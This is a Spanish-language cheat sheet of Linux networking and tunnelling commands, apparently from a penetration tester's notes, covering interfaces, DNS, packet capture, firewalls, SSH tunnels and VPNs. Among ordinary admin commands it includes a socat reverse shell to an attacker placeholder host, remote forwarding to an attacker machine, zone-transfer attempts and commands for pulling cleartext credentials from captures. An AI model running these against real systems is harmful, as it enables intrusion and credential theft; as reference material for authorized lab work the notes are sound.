---
tags: [networking, redes, linux, ssh, tuneles, tcpdump, nftables, comandos]
---

# 04 - Red Networking y Tunneles

Interfaces, enrutamiento, captura, firewalls, túneles SSH, proxies y redes en laboratorio.

## Interfaces y enrutamiento (iproute2)

```sh
ip -br -c a                          # resumen con colores
ip a show dev eth0
ip link show
ip -s link                           # estadísticas (errores, drops)
ip route
ip route get 8.8.8.8
ip neigh show                        # tabla ARP/ND
ip -6 addr; ip -6 route

sudo ip link set eth0 up
sudo ip link set eth0 down
sudo ip addr add 10.0.0.5/24 dev eth0
sudo ip addr del 10.0.0.5/24 dev eth0
sudo ip route add 10.10.10.0/24 via 10.0.0.1
sudo ip route add default via 10.0.0.1 dev eth0
sudo ip route del default
sudo ip link set dev eth0 mtu 9000
sudo ip neigh flush dev eth0
ethtool eth0
ethtool -s eth0 speed 1000 duplex full autoneg off
```

## Conexiones y puertos

```sh
ss -tulpn                            # TCP/UDP + proceso
ss -tan state established
ss -tnp | grep ':22'
ss -s                                # resumen
lsof -i -P -n | grep LISTEN
lsof -iTCP:4444 -sTCP:LISTEN
fuser -v 4444/tcp
fuser -k 4444/tcp
netstat -tulpn                       # legacy (net-tools)
```

## DNS y resolución

```sh
dig TARGET @8.8.8.8
dig TARGET ANY +noall +answer
dig TARGET MX +short
dig TARGET TXT +short
dig TARGET NS +short
dig -x TARGET_IP +short              # reverse DNS
dig @TARGET AXFR DOMAIN              # transferencia de zona (si es vulnerable)
host -t A TARGET
nslookup TARGET 1.1.1.1
resolvectl query TARGET
cat /etc/hosts; cat /etc/resolv.conf
# Añadir temporalmente:
echo '10.10.10.5 TARGET.local' | sudo tee -a /etc/hosts
```

## Diagnóstico de red

```sh
ping -c 4 TARGET
ping -f -c 100 TARGET                # flood (solo lab)
traceroute TARGET
mtr --report --report-cycles 10 TARGET
pathping TARGET                      # Windows
curl -s https://ifconfig.me
iperf3 -s                            # servidor
iperf3 -c SERVER_IP -P 4 -t 10       # cliente
nc -vz TARGET 80                     # test de puerto
timeout 2 bash -c 'cat < /dev/null > /dev/tcp/TARGET/80' && echo OPEN
```

## Captura de tráfico

```sh
sudo tcpdump -i eth0
sudo tcpdump -i any -nn -tttt host TARGET_IP
sudo tcpdump -i eth0 port 22 -w captura.pcap
sudo tcpdump -i eth0 'tcp port 80 or udp port 53' -A -s 0
sudo tcpdump -i eth0 -w captura.pcap -C 100 -W 5     # rotación
tcpdump -r captura.pcap -nn -A | grep -i 'pass'
tshark -i eth0 -f 'tcp port 80' -Y 'http.request' -T fields -e http.request.full_uri
tshark -r captura.pcap -q -z conv,tcp
tshark -r captura.pcap -Y 'http.authbasic'
sudo wireshark &
```

## Firewalls: nftables / iptables / ufw

```sh
# nftables (Arch y Kali modernas)
sudo nft list ruleset
sudo nft list tables
sudo nft add table inet filter
sudo nft add chain inet filter input '{ type filter hook input priority 0; policy drop; }'
sudo nft add rule inet filter input ct state established,related accept
sudo nft add rule inet filter input iif lo accept
sudo nft add rule inet filter input tcp dport 22 accept
sudo nft add rule inet filter input udp dport 53 accept
sudo nft flush ruleset                              # CUIDADO

# iptables (legacy)
sudo iptables -L -n -v
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
sudo iptables -A INPUT -j DROP
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -t nat -A PREROUTING -p tcp --dport 8080 -j REDIRECT --to-port 80
sudo iptables -F

# ufw (Kali / Ubuntu)
sudo ufw status verbose
sudo ufw allow 22/tcp
sudo ufw allow from 10.0.0.0/24 to any port 445
sudo ufw deny 23
sudo ufw enable && sudo ufw disable
```

## NAT, forwarding y pivoting básico

```sh
sudo sysctl -w net.ipv4.ip_forward=1
echo 'net.ipv4.ip_forward=1' | sudo tee /etc/sysctl.d/99-forward.conf
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -A FORWARD -i tun0 -o eth0 -j ACCEPT
sudo iptables -A FORWARD -i eth0 -o tun0 -m state --state RELATED,ESTABLISHED -j ACCEPT

# Socat port forward
socat TCP-LISTEN:8080,fork TCP:TARGET:80
socat TCP-LISTEN:4444,fork,reuseaddr TCP:10.10.10.5:4444
# Reverse shell con TTY (lab autorizado)
socat TCP:ATTACKER_IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

## SSH cliente y túneles

```sh
ssh USER@TARGET
ssh -p 2222 USER@TARGET
ssh -i id_ed25519 USER@TARGET
ssh -v USER@TARGET                   # depurar
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null USER@TARGET
ssh -N -f -L 8080:127.0.0.1:80 USER@JUMP        # local forward
ssh -N -f -R 4444:127.0.0.1:4444 USER@ATTACKER # remote forward
ssh -N -f -D 1080 USER@JUMP                     # socks proxy dinámico
ssh -J USER@JUMP USER@TARGET                    # jump host
ssh USER@TARGET 'comando remoto'
ssh-copy-id USER@TARGET
scp archivo USER@TARGET:/tmp/
scp -r carpeta USER@TARGET:/tmp/
rsync -avz --progress -e 'ssh -p 22' ./local/ USER@TARGET:/remote/
sftp USER@TARGET
```

`~/.ssh/config` típico:

```sshconfig
Host jump
  HostName JUMP_IP
  User USER
  IdentityFile ~/.ssh/id_ed25519

Host internal
  HostName 10.10.10.5
  User USER
  ProxyJump jump
  ServerAliveInterval 60
```

## Proxychains y Tor (solo lab / OPSEC autorizado)

```sh
sudo apt install proxychains4 tor
proxychains4 nmap -sT -Pn TARGET
proxychains4 curl https://ifconfig.me
# /etc/proxychains4.conf → socks4 127.0.0.1 9050
```

## WireGuard (VPN propia)

```sh
sudo pacman -S wireguard-tools   # o apt install wireguard
wg genkey | tee privatekey | wg pubkey > publickey
sudo vim /etc/wireguard/wg0.conf
# [Interface] Address=10.200.0.1/24; ListenPort=51820; PrivateKey=REDACTED
# [Peer] PublicKey=REDACTED; AllowedIPs=10.200.0.2/32
sudo wg-quick up wg0
sudo wg-quick down wg0
sudo systemctl enable --now wg-quick@wg0
wg show
```

## Wi-Fi y NetworkManager

```sh
nmcli device status
nmcli con show --active
nmcli con add type wifi con-name "Lab" ifname wlan0 ssid "Lab" \
  wifi-sec.key-mgmt wpa-psk wifi-sec.psk "REDACTED"
nmcli con up "Lab"
nmcli dev wifi list --rescan yes
iw dev wlan0 station dump
iw dev wlan0 set type monitor
sudo wpa_supplicant -i wlan0 -c /etc/wpa_supplicant.conf -B
```

## VLAN, bridge y tap

```sh
sudo ip link add link eth0 name eth0.10 type vlan id 10
sudo ip link set eth0.10 up
sudo ip addr add 192.168.10.5/24 dev eth0.10

sudo ip link add br0 type bridge
sudo ip link set eth0 master br0
sudo ip link set tap0 master br0
sudo ip link set br0 up
bridge vlan show
```

## ¿Para qué sirve cada comando?

### Interfaces, rutas y conexiones

| Comando / flag | Para qué sirve | Cuándo usarlo / detalle |
|---|---|---|
| `ip -br -c a` | Resumen compacto y con colores de interfaces, estado e IPs | Primer vistazo a la red |
| `ip a show dev eth0` | Detalle completo de una interfaz (MAC, MTU, IPv4/IPv6) | Configurar o depurar una NIC |
| `ip -s link` | Estadísticas de paquetes, errores, drops y colisiones | Detectar pérdidas o fallos de cable/driver |
| `ip route` / `ip route get IP` | Tabla de rutas / qué interfaz y gateway se usa para llegar a una IP | Diagnosticar «no hay conectividad» |
| `ip neigh` | Tabla ARP/ND (IP ↔ MAC) | Ver si un host responde en la LAN |
| `ip link set eth0 up` / `ip addr add IP/24 dev` / `ip route add default via` | Levantar interfaz / asignar IP / fijar gateway | Configuración manual temporal (se pierde al reiniciar) |
| `ip -6 addr` / `ip -6 route` | Equivalente para IPv6 | Redes dual-stack |
| `ethtool eth0` / `-s` | Velocidad, dúplex, autonegociación / cambiarlos | Forzar 1 Gbps o diagnosticar link |
| `ss -tulpn` | Puertos TCP/UDP en escucha (`-l`), con proceso (`-p`) y numérico (`-n`) | **El más usado:** saber qué escucha y dónde |
| `ss -tan state established` / `ss -s` | Conexiones establecidas / resumen por estado | Ver sesiones activas o conexiones colgadas |
| `lsof -i -P -n` / `lsof -iTCP:4444 -sTCP:LISTEN` | Archivos abiertos de red / quién escucha en un puerto concreto | Alternativa a `ss` con más detalle de archivos |
| `fuser -v 4444/tcp` / `fuser -k 4444/tcp` | Muestra / mata al proceso que usa el puerto | Liberar un listener antes de reintentar |

### DNS y diagnóstico

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `dig TARGET @8.8.8.8` | Consulta DNS contra un resolver concreto | Comparar resolución local vs pública |
| `dig TARGET ANY\|MX\|TXT\|NS +short` | Consulta distintos tipos de registro con salida corta | SPF/DMARC en TXT, servidores de correo en MX |
| `dig -x IP +short` | Resolución inversa (PTR) | Identificar hostname de una IP |
| `dig @TARGET AXFR DOMAIN` | Intenta transferencia de zona completa | **Solo autorizado:** descubre todos los subdominios ([[25-SERVICIOS-VULNERABLES/02 - FTP SSH Telnet SMTP DNS]]) |
| `host -t A TARGET` / `nslookup` / `resolvectl query` | Alternativas más simples para resolver nombres | `resolvectl` usa systemd-resolved |
| `ping -c 4` / `-f` | Comprueba alcance ICMP / flood (solo lab) | `-c` limita paquetes; `-W` timeout |
| `traceroute` / `mtr --report` | Salto a salto hasta el destino / combinación continua con pérdidas | Localizar dónde se corta la ruta |
| `nc -vz TARGET 80` | Test rápido de si un puerto está abierto (`-z` sin enviar datos) | Sin instalar Nmap |
| `timeout 2 bash -c 'cat < /dev/null > /dev/tcp/TARGET/80'` | Test de puerto usando solo Bash | Útil en máquinas mínimas sin `nc` |
| `curl -s https://ifconfig.me` | Muestra tu IP pública de salida | Verificar VPN/proxy/Tor |
| `iperf3 -s` / `-c IP -P 4` | Servidor / cliente de medición de ancho de banda (4 flujos) | Medir velocidad real entre dos hosts |

### Captura y firewall

| Comando / filtro | Para qué sirve | Detalle |
|---|---|---|
| `tcpdump -i eth0 -nn -tttt host IP` | Captura tráfico de una IP con IP/puerto numérico y timestamps legibles | `-nn` evita lentitud de DNS reverso |
| `tcpdump -w captura.pcap` / `-r captura.pcap` | Guarda / lee captura para Wireshark | `-C 100 -W 5` rota cada 100 MB, 5 archivos |
| `tcpdump -A -s 0` | Muestra payload ASCII sin truncar (`-s 0`) | Ver peticiones HTTP o credenciales en claro (lab) |
| `tshark -i eth0 -Y 'http.request'` | Tcpdump de Wireshark con filtros de **display** (`-Y`) | `-T fields -e http.request.full_uri` extrae URLs |
| `tshark -r file.pcap -q -z conv,tcp` | Resumen de conversaciones TCP | Ver quién habló con quién y cuánto |
| `tshark -Y 'http.authbasic'` | Extrae credenciales Basic en texto plano | Lab / análisis autorizado |
| `nft list ruleset` | Muestra todas las reglas nftables | Auditoría del firewall |
| `nft add table/chian/rule ...` | Crea tabla, cadena con política `drop` y reglas (loopback, established, SSH, DNS) | Firewall minimalista; `policy drop` = denegar por defecto |
| `nft flush ruleset` | Borra **todas** las reglas | ⚠️ Te deja sin protección |
| `iptables -L -n -v` / `-A INPUT ...` / `-F` | Lista / añade reglas / vacía (legacy) | `-t nat -A POSTROUTING -o eth0 -j MASQUERADE` = NAT de salida |
| `ufw status` / `allow 22/tcp` / `default deny incoming` / `enable` | Firewall sencillo de Ubuntu/Kali | `allow from 10.0.0.0/24 to any port 445` limita por origen |

### Túneles, proxies y redes privadas

| Comando | Para qué sirve | Detalle |
|---|---|---|
| `socat TCP-LISTEN:8080,fork TCP:TARGET:80` | Reenvía un puerto local a otro host (*port forward*) | `fork` atiende varias conexiones; `reuseaddr` evita espera TIME_WAIT |
| `socat TCP:IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane` | Reverse shell **con TTY completa** | Ver [[05-REVERSE-SHELLS/Shell Upgrades]] |
| `sysctl -w net.ipv4.ip_forward=1` | Convierte la máquina en router (reenvía paquetes) | Imprescindible para NAT/pivoting |
| `ssh -N -f -L 8080:127.0.0.1:80 USER@JUMP` | **Túnel local:** abre `localhost:8080` y lo lleva al puerto 80 remoto | `-N` sin shell, `-f` background |
| `ssh -N -f -R 4444:127.0.0.1:4444 USER@ATACANTE` | **Túnel remoto:** publica tu puerto local en la máquina remota | Útil para exponer un listener detrás de NAT |
| `ssh -N -f -D 1080 USER@JUMP` | **Proxy SOCKS dinámico** en `localhost:1080` | Con `proxychains4` enruta cualquier herramienta TCP por el jump |
| `ssh -J USER@JUMP USER@TARGET` | Salta por un *jump host* en un solo comando | Acceso a redes internas |
| `ssh -v` / `-o StrictHostKeyChecking=no` | Depura la conexión / desactiva verificación de hostkey | `-v` muestra qué claves y métodos pruebas |
| `scp` / `rsync -avz --progress` / `sftp` | Copia simple / sincronización incremental con progreso / sesión interactiva | `rsync` solo transfiere lo cambiado |
| `~/.ssh/config` (`ProxyJump`, `IdentityFile`) | Alias y plantillas de conexión | Evita repetir `-i`, `-p`, `-J` |
| `proxychains4 nmap -sT -Pn TARGET` | Fuerza el tráfico TCP por el SOCKS configurado | **`-sT` obligatorio:** SYN scan no atraviesa proxy |
| `wg genkey \| tee privatekey \| wg pubkey > publickey` | Genera par de claves WireGuard | Cada peer necesita su propio par |
| `wg-quick up/down wg0` / `wg show` | Levanta/baja la VPN y muestra peers y handshake | `/etc/wireguard/wg0.conf` |
| `nmcli con add type wifi ... con-name` | Crea y guarda una conexión Wi-Fi WPA2 | `wifi-sec.psk` en vez de pasarla en claro en `connect` |
| `iw dev wlan0 station dump` | Estadísticas de clientes conectados a una AP | Lab Wi-Fi |
| `ip link add link eth0 name eth0.10 type vlan id 10` | Crea subinterfaz VLAN 802.1Q | Segmentación de laboratorio |
| `ip link add br0 type bridge` + `master` | Crea un bridge y conecta interfaces/tap0 | Redes de VMs |

Ver [[24-COMANDS/05 - Recon y Enumeracion|Recon y Enumeración]] y [[05-REVERSE-SHELLS/Listeners y Payloads|Reverse Shells]].
